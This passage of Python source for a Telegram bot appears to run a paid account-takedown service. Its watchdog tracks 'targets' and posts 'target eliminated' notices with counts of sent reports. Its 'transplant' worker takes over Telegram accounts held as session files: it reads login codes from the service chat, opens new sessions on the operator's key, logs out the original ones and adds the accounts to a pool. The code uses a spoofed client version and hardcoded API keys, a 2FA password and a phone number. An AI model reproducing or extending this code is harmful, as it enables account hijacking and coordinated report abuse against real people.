                + "\n🕒 следующая проверка через минуту"),
            parse_mode=ParseMode.HTML, reply_markup=kb,
            disable_web_page_preview=True)
    except Exception as e:
        log.warning("watchdog alive ping failed: %s", e)


def _owner_tag(uid: int) -> str:
    """@username (id) of a watch owner for the admin copy."""
    try:
        rec = load_users().get(str(uid)) or {}
    except Exception:
        rec = {}
    un = str(rec.get("username") or "").strip()
    nm = str(rec.get("name") or "").strip()
    tag = f"@{un}" if un else (nm or "—")
    return f"{html_mod.escape(tag)} (<code>{uid}</code>)"


async def _watch_notify_dead(it: dict, st: str, reason: str) -> None:
    plain = html_mod.escape(str(it.get("raw") or it["entity"]))
    head = ("🔴 <b>Сообщение удалено</b>" if st == "msg_gone"
            else "🔴 <b>Цель снесена</b>")
    why = f"\n└─ причина: {html_mod.escape(reason)}" if reason else ""
    text = (bq(f"<b>{NAME}</b>  —  👁 Сторож") + f"\n\n{head}"
            + f"\n🎯 <code>{plain}</code>{why}"
            + f"\n🕒 {datetime.now().strftime('%d.%m %H:%M:%S')}")
    if it.get("admin_only"):
        extra = (f"\n💬 <code>{html_mod.escape(str(it.get('origin') or ''))}</code>"
                 if it.get("origin") else "")
        await _admin_send(text + extra)
        return
    if not _BOT:
        return
    try:
        await _BOT.send_message(it["uid"], _cx(text),
                                parse_mode=ParseMode.HTML,
                                disable_web_page_preview=True)
    except Exception:
        pass
    # the admin hears about every user's loss: the owner may never report it
    try:
        uid = int(it.get("uid") or 0)
    except (TypeError, ValueError):
        uid = 0
    if uid and uid != int(ADMIN_ID or 0):
        await _admin_send(text + "\n👤 владелец: " + _owner_tag(uid))


async def _kill_channel_notify(it: dict, st: str, reason: str) -> None:
    """One line into the public log channel when a watched target dies."""
    ent = it.get("entity")
    meta = it.get("meta") or _WATCH_META.get(_target_key(ent)) or {}
    type_map = {
        "bot": "\u0411\u043e\u0442",
        "account": "\u0410\u043a\u043a\u0430\u0443\u043d\u0442",
        "channel": "\u041a\u0430\u043d\u0430\u043b",
        "group": "\u0413\u0440\u0443\u043f\u043f\u0430",
    }
    if st == "msg_gone":
        kind = "\u0421\u043e\u043e\u0431\u0449\u0435\u043d\u0438\u0435"
    else:
        kind = type_map.get(str(meta.get("type") or ""), "")
        if not kind and re.fullmatch(r"-100\d+", str(ent or "")):
            kind = "\u041a\u0430\u043d\u0430\u043b"
        if not kind:
            if it.get("kind") == "invite":
                kind = "\u0413\u0440\u0443\u043f\u043f\u0430/\u043a\u0430\u043d\u0430\u043b"
            elif it.get("kind") == "url":
                kind = "\u041f\u043e\u0441\u0442/\u0441\u043e\u043e\u0431\u0449\u0435\u043d\u0438\u0435"
            elif it.get("msg_id"):
                kind = "\u0421\u043e\u043e\u0431\u0449\u0435\u043d\u0438\u0435"
            else:
                kind = "\u0410\u043a\u043a\u0430\u0443\u043d\u0442"

    if it.get("msg_id"):
        # a removed message is a message, not the chat it lived in: the chat's
        # type would make the notice read like the whole group was taken down
        kind = "\u0421\u043e\u043e\u0431\u0449\u0435\u043d\u0438\u0435"

    raw = str(ent or it.get("raw") or "")
    uname = str(meta.get("username") or "").strip().lstrip("@")
    if not uname and it.get("kind") == "entity":
        cand = raw.lstrip("@")
        if re.fullmatch(r"[A-Za-z][A-Za-z0-9_]{3,31}", cand):
            uname = cand
    tid = meta.get("id")
    if tid is None and re.fullmatch(r"-?\d+", raw):
        tid = raw

    link = ""
    if uname:
        link = f"https://t.me/{uname}"
        if it.get("msg_id"):
            link += f"/{it['msg_id']}"
    elif tid is not None and str(tid).startswith("-100"):
        link = f"https://t.me/c/{abs(int(tid)) - 1000000000000}"
        if it.get("msg_id"):
            link += f"/{it['msg_id']}"

    ok_n, fail_n = _target_stat_get(ent, it.get("raw"),
                                    meta.get("username"))
    # one identifier only: the username when the target has one, the numeric id
    # otherwise. A removed message names its own link - the chat's @username
    # there would point at the wrong thing.
    if it.get("msg_id"):
        ident = link or (str(tid) if tid is not None else (raw or "\u2014"))
    elif uname:
        ident = f"@{uname}"
    elif tid is not None:
        ident = str(tid)
    else:
        ident = (str(meta.get("title") or "").strip() or raw or "\u2014")
    body = bq(
        "<b>\u0422\u0438\u043f:</b> <b>" + kind + "</b>\n"
        + "<b>\u042e\u0437\u0435\u0440\u043d\u0435\u0439\u043c:</b> <b>"
        + html_mod.escape(ident) + "</b>\n"
        + "<b>\u041e\u0442\u043f\u0440\u0430\u0432\u043b\u0435\u043d\u043e \u0437\u0430 \u0432\u0441\u0451 \u0432\u0440\u0435\u043c\u044f:</b> <b>"
        + str(ok_n) + "</b> \U0001f7e2, <b>" + str(fail_n)
        + "</b> \U0001f534.")
    bot_name = (_RUNTIME_BOT_USERNAME
                or (os.getenv("ARCH_BOT_USERNAME") or "").strip())
    bot_line = f"@{bot_name}" if bot_name else NAME
    text = ("\U0001f4a3 <b>\u0426\u0435\u043b\u044c \u0443\u0441\u0442\u0440\u0430\u043d\u0435\u043d\u0430:</b>\n"
            + body
            + "\n\n<b>\u0411\u043e\u0442:</b> <b>"
            + html_mod.escape(bot_line) + "</b>")
    sent = False
    err = ""
    if _BOT is not None:
        try:
            await _BOT.send_message(KILL_CHANNEL_ID, text,
                                    parse_mode=ParseMode.HTML,
                                    disable_web_page_preview=True)
            sent = True
        except Exception as e:
            err = f"{type(e).__name__}: {e}"
            log.warning("kill channel post failed: %s", e)
    if not sent:
        try:
            sent = await send_main(KILL_CHANNEL_ID, text,
                                   parse_mode=ParseMode.HTML,
                                   disable_web_page_preview=True)
        except Exception as e:
            err = f"{type(e).__name__}: {e}"
            log.warning("kill channel fallback failed: %s", e)
    if sent:
        log.info("kill notice posted: %s (%s)", ent, kind)
    else:
        log.warning("kill notice NOT delivered: %s", ent)
        # the owner has to hear about a dead target even when the channel
        # refuses the post (bot demoted, channel moved, token swapped)
        try:
            await _admin_send("\u26a0\ufe0f \u0426\u0435\u043b\u044c "
                              "\u0443\u0441\u0442\u0440\u0430\u043d"
                              "\u0435\u043d\u0430, \u043d\u043e "
                              "\u043f\u043e\u0441\u0442 \u0432 "
                              "\u043a\u0430\u043d\u0430\u043b "
                              "\u043b\u043e\u0433\u043e\u0432 "
                              "\u043d\u0435 \u0443\u0448\u0451\u043b: "
                              + ent + " \u00b7 " + (err or "\u043d\u0435"
                              "\u0438\u0437\u0432\u0435\u0441\u0442"
                              "\u043d\u0430\u044f "
                              "\u043e\u0448\u0438\u0431\u043a\u0430")[:220])
        except Exception:
            pass


async def watch_sweep(force: bool = False) -> None:
    d = load_watch()
    now = time.time()
    before = len(d["items"])
    d["items"] = [it for it in d["items"] if it.get("until", 0) > now]
    changed = len(d["items"]) != before
    sessions = _watch_pool()
    # an id is parked for an hour; a username is retried on the next sweep
    items = (list(d["items"]) if force else
             [x for x in d["items"]
              if float(x.get("_unres_until") or 0) <= now
              or _watch_username(x.get("entity"))])
    for x in items:
        if x.pop("_unres_until", None) is not None:
            changed = True
    if not items:
        if changed:
            save_watch(d)
        return
    outs = await asyncio.gather(
        *[asyncio.wait_for(_watch_check_one(it, sessions), 120)
          for it in items],
        return_exceptions=True)
    deaths, pings = [], []
    for r in outs:
        if not isinstance(r, tuple) or len(r) != 3:
            continue
        wid, st, reason = r
        if st == "error":
            # ошибка сессии — не трогаем счётчик страйков
            continue
        cur = next((x for x in d["items"] if x["id"] == wid), None)
        if cur is None:
            continue
        if st == "alive":
            # сброс страйков при живой цели
            if cur.get("strikes", 0) != 0:
                cur["strikes"] = 0
                changed = True
            if cur.get("status") != "alive":
                cur["status"] = "alive"
                changed = True
            _meta = _WATCH_META.get(_target_key(cur.get("entity")))
            if _meta and cur.get("meta") != _meta:
                cur["meta"] = _meta
                changed = True
            cur.pop("_gone_at", None)
            last = float(cur.get("last_ping") or 0)
            if not cur.get("silent") and now - last >= WATCH_ALIVE_PING:
                cur["last_ping"] = now
                changed = True
                pings.append(cur)
            continue
        # ── плохой статус (dead / msg_gone / mismatch) ───────────────
        # Инкрементируем страйк. Убираем цель только при
        # strikes >= WATCH_STRIKES_TO_ALERT (из monitor.py).
        # Это дополнительный слой защиты поверх CONFIRM_ATTEMPTS:
        # даже если проба подтверждена, нужен второй «свип» с тем же
        # результатом прежде чем отправить алерт.
        cur["strikes"] = cur.get("strikes", 0) + 1
        strike_n = cur["strikes"]
        log.info("watchdog: %s %s strike %d/%d",
                 cur.get("entity"), st, strike_n, WATCH_STRIKES_TO_ALERT)
        changed = True

        if strike_n < WATCH_STRIKES_TO_ALERT:
            # ещё не добрали — ждём следующего свипа
            if st == "msg_gone" and cur.get("_gone_at") is None:
                cur["_gone_at"] = now
            continue

        # достигли порога — фиксируем смерть
        cur.pop("_gone_at", None)
        cur["strikes"] = 0   # сбрасываем чтобы restart не задвоил алерт
        d["items"] = [x for x in d["items"] if x["id"] != wid]
        deaths.append((cur, st, reason))
        changed = True
    ledger = d.setdefault("dead", {})
    for k, ts in list(ledger.items()):
        if now - float(ts or 0) > WATCH_DEAD_TTL:
            ledger.pop(k, None)
            changed = True
    to_notify = []
    for cur, st, reason in deaths:
        key = _watch_key(cur)
        if key in ledger:
            continue          # already reported — restart must not repeat it
        ledger[key] = now
        to_notify.append((cur, st, reason))
        changed = True
    if changed:
        save_watch(d, force=bool(deaths))
    for cur, st, reason in to_notify:
        await _watch_notify_dead(cur, st, reason)
        await _kill_channel_notify(cur, st, reason)
    for cur in pings:
        await _watch_notify_alive(cur)


async def watch_loop() -> None:
    log.info("watchdog: sweep every %ss", WATCH_INTERVAL)
    await asyncio.sleep(WATCH_START_DELAY)
    while True:
        started = time.time()
        try:
            await watch_sweep()
        except asyncio.CancelledError:
            return
        except Exception as e:
            log.warning("watchdog sweep failed: %s", e)
        await asyncio.sleep(max(5.0, WATCH_INTERVAL - (time.time() - started)))


async def _force_sweep() -> None:
    """Two back-to-back sweeps: one bad probe is a strike, the second sweep
    pushes it over the two-strike gate, while a transient error still
    resets on the next good probe."""
    try:
        await watch_sweep(force=True)
        await asyncio.sleep(2)
        await watch_sweep(force=True)
    except Exception as e:
        log.warning("forced sweep failed: %s", e)


@router.message(Command("recheck"))
async def cmd_recheck(msg: Message):
    """Admin: re-probe every watched target now, bypassing park/throttle."""
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    items = load_watch().get("items") or []
    await msg.answer(f"🔎 Перепроверяю цели: {len(items)}")
    asyncio.create_task(_force_sweep())


def kb_watch() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn(text="➕ Добавить цель", callback_data="watch:add")],
        [_btn(text="📋 Мои цели", callback_data="watch:list"),
         _btn(text="❌ Снять все", callback_data="watch:clear")],
        [_btn(text="⬅️ Назад", callback_data="back:home")],
    ])


def watch_menu_text(uid: int) -> str:
    mine = _watch_list(uid)
    rows = "\n".join(
        f"{'🟢' if it['status'] == 'alive' else '🔴'} "
        f"{'🔕 ' if it.get('silent') else ''}"
        f"<code>{html_mod.escape(str(it['raw'])[:60])}</code>"
        for it in mine) or "<i>пусто</i>"
    return (bq(f"<b>{NAME}</b>  —  👁 Сторож")
            + "\n\nСледит за целями и присылает событие, когда цель удалят."
            + "\nПроверка раз в минуту."
            + f"\n\n<b>Под наблюдением ({len(mine)}/{WATCH_MAX_PER_USER}):</b>\n{rows}")


@router.message(F.text.startswith("/watch"))
async def watch_cmd(msg: Message, state: FSMContext):
    subs = load_subs()
    s, _ = sub_quality(subs, msg.from_user.id)
    if s in ("free", "expired") and not user_is_admin(msg.from_user.id):
        await msg.answer(_cx(
            bq(f"<b>{NAME}</b>") + "\n\n🔒 Сторож доступен с подпиской."),
            parse_mode=ParseMode.HTML)
        return
    await state.clear()
    await msg.answer(_cx(watch_menu_text(msg.from_user.id)),
                     parse_mode=ParseMode.HTML, reply_markup=kb_watch())


@router.callback_query(F.data.startswith("watch:"))
async def watch_menu(cb: CallbackQuery, state: FSMContext):
    act = cb.data.split(":", 1)[1]
    uid = cb.from_user.id
    subs = load_subs()
    s, _ = sub_quality(subs, uid)
    if s in ("free", "expired") and not user_is_admin(uid):
        await cb.answer("🔒 Нужна подписка", show_alert=True)
        return
    if act.startswith("mute:"):
        await cb.answer()          # ack first: a slow save must not eat the tap
        try:
            wid = int(act.split(":", 1)[1])
        except ValueError:
            return
        d = load_watch()
        hit = next((it for it in d["items"]
                    if it["id"] == wid and it["uid"] == uid), None)
        if hit is None:
            # цель уже снята (снесли или убрали) — старый пинг надо закрыть
            await ui_edit(cb.message, _cx(
                bq(f"<b>{NAME}</b>  —  👁 Сторож")
                + "\n\n⚪️ <b>Цель уже снята со сторожа</b>"
                + "\nуведомлений по ней больше не будет"), None)
            return
        hit["silent"] = True
        hit["last_ping"] = time.time()
        save_watch(d, force=True)
        plain = html_mod.escape(str(hit.get("raw") or hit["entity"]))
        await ui_edit(cb.message, _cx(
            bq(f"<b>{NAME}</b>  —  👁 Сторож")
            + "\n\n🔕 <b>Тишина включена</b>"
            + f"\n🎯 <code>{plain}</code>"
            + "\n\nНапишу только если цель снесут."), None)
        return
    if act == "add":
        await safe_edit(cb.message, _cx(
            bq(f"<b>{NAME}</b>  —  👁 Сторож")
            + "\n\n🎯 Пришли цель одним сообщением:"
            + "\n<code>@username</code> · <code>t.me/ссылка</code> · "
              "пригл-ссылка <code>t.me/+...</code> · http-ссылка"),
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn(text="⬅️ Назад", callback_data="watch:menu")],
            ]))
        await state.set_state(WatchFSM.enter)
        await cb.answer()
        return
    if act == "clear":
        n = _watch_remove_all(uid)
        await safe_edit(cb.message, _cx(watch_menu_text(uid)),
                        parse_mode=ParseMode.HTML, reply_markup=kb_watch())
        await cb.answer(f"снято: {n}" if n else "пусто",
                        show_alert=bool(n))
        return
    await safe_edit(cb.message, _cx(watch_menu_text(uid)),
                    parse_mode=ParseMode.HTML, reply_markup=kb_watch())
    await cb.answer()


@router.message(WatchFSM.enter)
async def watch_enter(msg: Message, state: FSMContext):
    item, why = _watch_add(msg.from_user.id, msg.text or "")
    try:
        await msg.delete()
    except Exception:
        pass
    if item is None:
        await msg.answer(_cx(f"❌ {why}"), parse_mode=ParseMode.HTML)
        return
    await msg.answer(_cx(watch_menu_text(msg.from_user.id)),
                     parse_mode=ParseMode.HTML, reply_markup=kb_watch())
    await state.clear()


# ── transplant: lolz-сессии → живые _new-сессии (фоновый воркер) ─────
TRANSPLANT_FOLDER = Path(__file__).parent / "lolz"
TRANSPLANT_READY = Path(__file__).parent / "lolz" / "_ready"
TRANSPLANT_READY.mkdir(parents=True, exist_ok=True)   # SQLite needs the dir
TRANSPLANT_OUT = TRANSPLANT_READY   # ждут подтверждения админа
TRANSPLANT_CLOUD_PASS = "Ali095095"
TRANSPLANT_INTERVAL = 180        # проход каждые 3 мин
TRANSPLANT_START_DELAY = 30
TRANSPLANT_CAP = 5               # параллельные пересадки
TRANSPLANT_CODE_WAIT = 30        # секунд ждём код от 777000
# телефоны, которые воркер не пересаживает и не кикает
TRANSPLANT_EXCLUDE_PHONES = {"917066653092"}
TRANSPLANT_EXCLUDE_STEMS = {"s917066653092"}

_TRANSPLANT_API_PAIRS = [
    (24565698, "5a084b434f8505ace703485b9da85040"),
    (27904162, "e7cba879b1c643ba77490bf328df5eab"),
    (23037915, "50f06f5b2223586fde0d1379ea91ebc7"),
    (29512095, "0b29a7d42fff002856b9bed64f7ec919"),
    (25055016, "25edf5b7becebe91a2d61fe8d9d9931b"),
]

_transplant_sem = asyncio.Semaphore(TRANSPLANT_CAP)


TRANSPLANT_KEEP = TRANSPLANT_FOLDER / "_keep"
TRANSPLANT_DONE = TRANSPLANT_FOLDER / "_done"


def _git_sync(rel_paths: list[str], msg: str, attempts: int = 5) -> bool:
    """Blocking add+commit+pull --rebase+push, verified by exit code.
    True only when the commit is really on origin/main — the transplant
    worker makes no destructive move until this returns True."""
    base = Path(__file__).parent
    for rel in rel_paths:
        try:
            subprocess.run(["git", "add", "-A", "--", rel], cwd=base,
                           timeout=60, check=False, capture_output=True)
        except Exception as e:
            log.warning("git add %s failed: %s", rel, e)
            return False
    r = subprocess.run(["git", "-c", "user.name=arch-bot",
                        "-c", "user.email=arch@users.noreply.github.com",
                        "commit", "-m", msg], cwd=base, timeout=90,
                       check=False, capture_output=True)
    if r.returncode != 0:
        # nothing new to commit — accept only if every path is already
        # tracked in HEAD, otherwise the file never reached the repo
        tracked = subprocess.run(["git", "ls-files", "--error-unmatch",
                                  *rel_paths], cwd=base, timeout=30,
                                 check=False, capture_output=True)
        if tracked.returncode == 0:
            return True
        log.warning("git commit failed for %s: %s", rel_paths,
                    (r.stderr or b"")[:300])
        return False
    # No runtime pull --rebase: it replaced session files under live sqlite
    # handles (SQLITE_READONLY_DBMOVED). The Contents API is the durable path.
    p = subprocess.run(["git", "push", "origin", "HEAD:main"], cwd=base,
                       timeout=90, check=False, capture_output=True)
    if p.returncode == 0:
        log.info("git push ok: %s", msg)
        return True
    log.warning("git push rejected (no runtime rebase): %s", msg)
    return False


async def _persist_paths(rel_paths: list[str], msg: str) -> bool:
    """Push the given repo paths through the Contents API. No rebase, no
    merge conflicts, one honest ok/fail per file. Falls back to _git_sync
    when the token or repo name is missing (local runs)."""
    tok = os.getenv("GITHUB_TOKEN") or os.getenv("GH_TOKEN")
    repo = os.getenv("GITHUB_REPOSITORY")
    if not (tok and repo):
        return _git_sync(rel_paths, msg)
    headers = {"Authorization": f"Bearer {tok}",
               "Accept": "application/vnd.github+json",
               "X-GitHub-Api-Version": "2022-11-28"}
    base = Path(__file__).parent
    ok = True
    timeout = aiohttp.ClientTimeout(total=45)
    async with aiohttp.ClientSession(timeout=timeout) as s:
        for rel in rel_paths:
            p = base / rel
            url = f"https://api.github.com/repos/{repo}/contents/{rel}"
            done = False
            for attempt in range(3):
                sha = None
                try:
                    async with s.get(url, headers=headers,
                                     params={"ref": "main"}) as r:
                        if r.status == 200:
                            sha = (await r.json(content_type=None)).get("sha")
                except Exception as e:
                    log.warning("api get %s: %s", rel, e)
                try:
                    if p.exists():
                        body = {"message": msg, "branch": "main",
                                "content": base64.b64encode(
                                    p.read_bytes()).decode("ascii")}
                        if sha:
                            body["sha"] = sha
                        async with s.put(url, headers=headers, json=body) as r:
                            if r.status in (200, 201):
                                log.info("api put ok: %s", rel)
                                done = True
                                break
                            log.warning("api put %s -> %s", rel, r.status)
                    else:
                        if not sha:
                            done = True
                            break
                        async with s.delete(url, headers=headers,
                                            json={"message": msg,
                                                  "sha": sha,
                                                  "branch": "main"}) as r:
                            if r.status in (200, 204):
                                log.info("api delete ok: %s", rel)
                                done = True
                                break
                            log.warning("api delete %s -> %s", rel, r.status)
                except Exception as e:
                    log.warning("api persist %s: %s", rel, e)
                await asyncio.sleep(1.5 * (attempt + 1))
            if not done:
                ok = False
    if ok:
        return True
    log.warning("api persist incomplete for %s — git fallback", rel_paths)
    return _git_sync(rel_paths, msg)


def _transplant_file(sess: Path) -> Path:
    """_transplant_list() hands back suffix-less stems (Telethon adds
    .session on connect) — resolve the real file on disk."""
    if sess.suffix == ".session":
        return sess
    cand = Path(str(sess) + ".session")
    return cand if cand.exists() else sess


async def _transplant_backup(sess: Path) -> bool:
    """Copy the source session into lolz/_keep and push it. Runs before the
    reset, so a job that dies mid-flight cannot take the account with it."""
    src = _transplant_file(sess)
    try:
        TRANSPLANT_KEEP.mkdir(parents=True, exist_ok=True)
        dest = TRANSPLANT_KEEP / f"{sess.stem}.session"
        if src.resolve() != dest.resolve():
            shutil.copy2(src, dest)
    except Exception as e:
        log.warning("transplant backup copy failed: %s", e)
        return False
    rel = str(dest.relative_to(Path(__file__).parent)).replace("\\", "/")
    return await _persist_paths([rel], f"transplant: backup {sess.stem}")


async def _transplant_archive_source(sess: Path) -> None:
    """Move a finished/unusable source out of the lolz pick-up folder so the
    worker stops touching it, and persist the move."""
    base = Path(__file__).parent
    src = _transplant_file(sess)
    try:
        TRANSPLANT_DONE.mkdir(parents=True, exist_ok=True)
        dest = TRANSPLANT_DONE / f"{sess.stem}.session"
        if src.exists():
            shutil.move(str(src), str(dest))
        for ext in (".session-journal", "-journal"):
            Path(str(src) + ext).unlink(missing_ok=True)
    except Exception as e:
        log.warning("transplant archive %s failed: %s", sess.stem, e)
        return
    rels = [str(dest.relative_to(base)).replace("\\", "/"),
            str(src.relative_to(base)).replace("\\", "/")]
    await _persist_paths(rels, f"transplant: {sess.stem} archived")


async def _transplant_drop_source(sess: Path) -> None:
    """Source already spent: remove its .session/.json locally and persist
    the deletion, so the lolz folder holds only real candidates. The pool
    copy shares the same auth key and dies with the logout, so it goes too."""
    base = Path(__file__).parent
    src = _transplant_file(sess)
    rels = []
    for p in (src, TRANSPLANT_FOLDER / f"{sess.stem}.json",
              SESSIONS_DIR / f"{sess.stem}.session",
              SESSIONS_DIR / f"{sess.stem}.json"):
        try:
            rel = str(p.relative_to(base)).replace("\\", "/")
        except ValueError:
            continue
        if not p.exists():
            continue
        try:
            p.unlink(missing_ok=True)
        except Exception as e:
            log.warning("transplant %s: unlink failed: %s", sess.stem, e)
        rels.append(rel)
    for ext in (".session-journal", "-journal"):
        Path(str(src) + ext).unlink(missing_ok=True)
    if rels:
        await _persist_paths(rels, f"transplant: {sess.stem} moved out")


async def _admin_send(text: str, kb=None) -> None:
    """Admin notice from wherever the code runs: the bot process has _BOT,
    the transplant workflow builds a short-lived one from the token."""
    if not ADMIN_ID:
        return
    bot = _BOT
    own = False
    if bot is None:
        token = (os.getenv("ARCH_BOT_TOKEN")
                 or os.getenv("BOT_TOKEN") or "").strip()
        if not token:
            log.warning("admin notify skipped: no bot token")
            return
        bot = Bot(token)
        own = True
    try:
        await bot.send_message(int(ADMIN_ID), text, parse_mode=ParseMode.HTML,
                               reply_markup=kb, disable_web_page_preview=True)
    except Exception as e:
        log.warning("admin notify failed: %s", e)
    finally:
        if own:
            try:
                await bot.session.close()
            except Exception:
                pass


async def notify_admin_ready(name: str, phone: str, ready: int) -> None:
    """One message per successful transplant with the pool button."""
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        _btn(text="💡 Добавить в пул",
                             style="success",
                             callback_data="pool:addready")]])
    await _admin_send(
        bq(f"<b>{NAME}</b>  ·  ✅ Пересадка")
        + f"\n\n<code>{html_mod.escape(name)}_new</code> — +{html_mod.escape(phone)}"
        + "\n🔐 новая сессия на нашем ключе, старая выведена"
        + f"\n📦 ждут подтверждения: <b>{ready}</b>",
        kb)


async def add_ready_to_pool() -> list[str]:
    """Move every verified `lolz/_ready/*_new.session` into the pool, inherit
    the source proxy pin, clear dead/suspect marks, persist all of it."""
    TRANSPLANT_READY.mkdir(parents=True, exist_ok=True)
    moved, rels = [], []
    for src in sorted(TRANSPLANT_READY.glob("*_new.session")):
        dest = SESSIONS_DIR / src.name
        try:
            shutil.move(str(src), str(dest))
        except Exception as e:
            log.warning("pool add %s: move failed: %s", src.stem, e)
            continue
        moved.append(src.stem)
        rels.append(f"sessions/{src.name}")
        js = TRANSPLANT_READY / f"{src.stem}.json"
        if js.exists():
            try:
                shutil.move(str(js), str(SESSIONS_DIR / js.name))
                rels.append(f"sessions/{js.name}")
            except Exception as e:
                log.warning("pool add %s: meta move failed: %s", src.stem, e)
        rels.append(f"lolz/_ready/{src.name}")
        rels.append(f"lolz/_ready/{src.stem}.json")
    if not moved:
        return []
    pins = _load_pins()
    pinned = False
    for name in moved:
        if name in pins:
            continue
        src_pin = pins.get(name[:-4]) if name.endswith("_new") else None
        if src_pin:
            pins[name] = {"url": src_pin.get("url"), "since": int(time.time())}
            pinned = True
    if pinned:
        try:
            SESSION_PIN_FILE.write_text(
                json.dumps(pins, ensure_ascii=False, indent=1), encoding="utf-8")
            rels.append("session_proxy.json")
        except Exception as e:
            log.warning("pool add: pin write failed: %s", e)
    st = _status_load()
    cleared = False
    for key in ("dead", "suspect"):
        lst = st.get(key) or []
        keep = [n for n in lst if n not in moved]
        if len(keep) != len(lst):
            st[key] = keep
            cleared = True
    if cleared:
        try:
            SESSION_STATUS_FILE.write_text(
                json.dumps(st, ensure_ascii=False, indent=1), encoding="utf-8")
            rels.append("session_status.json")
        except Exception as e:
            log.warning("pool add: status write failed: %s", e)
    await _persist_paths(rels, f"pool: add {len(moved)} transplanted")
    log.info("pool: added %s", ", ".join(moved))
    return moved


@router.callback_query(F.data == "pool:addready")
async def pool_add_ready(cb: CallbackQuery):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    await cb.answer()
    moved = await add_ready_to_pool()
    if not moved:
        await safe_edit(cb.message, _cx(
            bq(f"<b>{NAME}</b>  ·  📥 Пул")
            + "\n\nПересаженных сессий в очереди нет."),
            parse_mode=ParseMode.HTML)
        return
    await safe_edit(cb.message, _cx(
        bq(f"<b>{NAME}</b>  ·  📥 Пул пополнен")
        + f"\n\n✅ Добавлено: <b>{len(moved)}</b>\n"
        + "\n".join(f"• <code>{html_mod.escape(n)}</code>" for n in moved)
        + f"\n\n🧷 В пуле сейчас: <b>{len(load_sessions())}</b>"),
        parse_mode=ParseMode.HTML)


TRANSPLANT_QUEUE = Path(__file__).parent / "lolz_queue.json"
TRANSPLANT_RETRY_SEC = 30 * 60      # 30 минут между попытками
TRANSPLANT_MIN_AGE_SEC = 24 * 3600  # Telegram не даёт кикать свежие сессии
LOLZ_AGE_FILE = Path(__file__).parent / "lolz_age.json"


def _age_load() -> dict:
    try:
        return json.loads(LOLZ_AGE_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}


def _age_save(d: dict) -> None:
    try:
        LOLZ_AGE_FILE.write_text(
            json.dumps(d, ensure_ascii=False, indent=1), encoding="utf-8")
    except Exception as e:
        log.warning("lolz age save failed: %s", e)


def _queue_load() -> dict:
    try:
        return json.loads(TRANSPLANT_QUEUE.read_text(encoding="utf-8"))
    except Exception:
        return {}


def _queue_save(q: dict) -> None:
    try:
        TRANSPLANT_QUEUE.write_text(
            json.dumps(q, ensure_ascii=False, indent=1), encoding="utf-8")
    except Exception as e:
        log.warning("transplant queue save failed: %s", e)


def _transplant_due_list() -> list[Path]:
    """Sources whose cooldown is over. A newly seen source is scheduled
    now+30min and skipped, so a fresh drop never runs on arrival."""
    q = _queue_load()
    ages = _age_load()
    now = time.time()
    due, changed, age_changed = [], False, False
    for sess in _transplant_list():
        born = ages.get(sess.stem)
        if not born:
            ages[sess.stem] = int(now)
            born = ages[sess.stem]
            age_changed = True
            log.info("transplant %s: age tracked from now", sess.stem)
        wait = float(born) + TRANSPLANT_MIN_AGE_SEC - now
        if wait > 0:
            e = q.get(sess.stem) or {}
            e["next_try"] = float(born) + TRANSPLANT_MIN_AGE_SEC
            q[sess.stem] = e
            changed = True
            log.info("transplant %s: too fresh — sits in lolz, %ss left",
                     sess.stem, int(wait))
            continue
        e = q.get(sess.stem)
        if not e:
            q[sess.stem] = {"next_try": now + TRANSPLANT_RETRY_SEC,
                            "tries": 0, "added": int(now)}
            changed = True
            log.info("transplant %s: queued, first try in %ss", sess.stem,
                     TRANSPLANT_RETRY_SEC)
            continue
        left = float(e.get("next_try") or 0) - now
        if left <= 0:
            due.append(sess)
        else:
            log.info("transplant %s: cooling down %ss", sess.stem, int(left))
    if changed:
        _queue_save(q)
    if age_changed:
        _age_save(ages)
    return due


async def _transplant_mark(sess: Path, ok: bool) -> None:
    """Success drops the source from the queue; failure re-arms 30 minutes."""
    q = _queue_load()
    if ok:
        q.pop(sess.stem, None)
    else:
        e = q.get(sess.stem) or {"tries": 0}
        e["tries"] = int(e.get("tries") or 0) + 1
        e["next_try"] = time.time() + TRANSPLANT_RETRY_SEC
        e["last_try"] = int(time.time())
        q[sess.stem] = e
        log.info("transplant %s: failed, retry in %ss (try %s)", sess.stem,
                 TRANSPLANT_RETRY_SEC, e["tries"])
    _queue_save(q)
    await _persist_paths(["lolz_queue.json"], f"transplant queue: {sess.stem}")


def _transplant_list() -> list[Path]:
    """Pending sources live in lolz/_keep after the backup step; the root
    folder is only the old pick-up location. Never touch _new/_done."""
    folder = TRANSPLANT_KEEP if TRANSPLANT_KEEP.exists() else TRANSPLANT_FOLDER
    if not folder.exists():
        return []
    return sorted(p.with_suffix("") for p in folder.glob("*.session")
                  if "_new" not in p.stem)


def _transplant_cleanup_partial(path: Path) -> None:
    for ext in (".session", ".session-journal"):
        try:
            Path(str(path) + ext).unlink(missing_ok=True)
        except Exception:
            pass


async def _ready_new_alive(name: str) -> bool:
    """A `_new` sitting in lolz/_ready only counts if it still logs in. A run
    killed mid-sign-in leaves an unauthorized file there; dropping the source
    on top of it would cost the account."""
    path = TRANSPLANT_READY / f"{name}_new"
    if not Path(str(path) + ".session").exists():
        return False
    api_id, api_hash = random.choice(_TRANSPLANT_API_PAIRS)
    client = TelegramClient(str(path), api_id, api_hash,
                            system_version="4.16.30-vxCUSTOM")
    try:
        await asyncio.wait_for(client.connect(), timeout=15)
        return bool(await client.is_user_authorized())
    except Exception as e:
        log.warning("transplant %s: ready probe failed: %s", name, e)
        return False
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass


async def _transplant_read_code(client, timeout: float,
                                after_ts: float | None = None) -> str | None:
    """5–6 digit login code from the 777000 service chat. Live updates are
    the fast path; a polling loop covers runners that never deliver updates."""
    from telethon import events as _tlev
    fut = asyncio.get_running_loop().create_future()
    rx = re.compile(r"\b(\d{5,6})\b")

    def _pick(text: str) -> str | None:
        m = rx.search(text or "")
        return m.group(1) if m else None

    def _offer(text: str, where: str, date=None) -> None:
        code = _pick(text)
        if not code or fut.done():
            return
        if after_ts is not None and date is not None:
            try:
                if float(date.timestamp()) < after_ts - 10:
                    log.info("transplant: stale code ignored (%s)", where)
                    return
            except Exception:
                pass
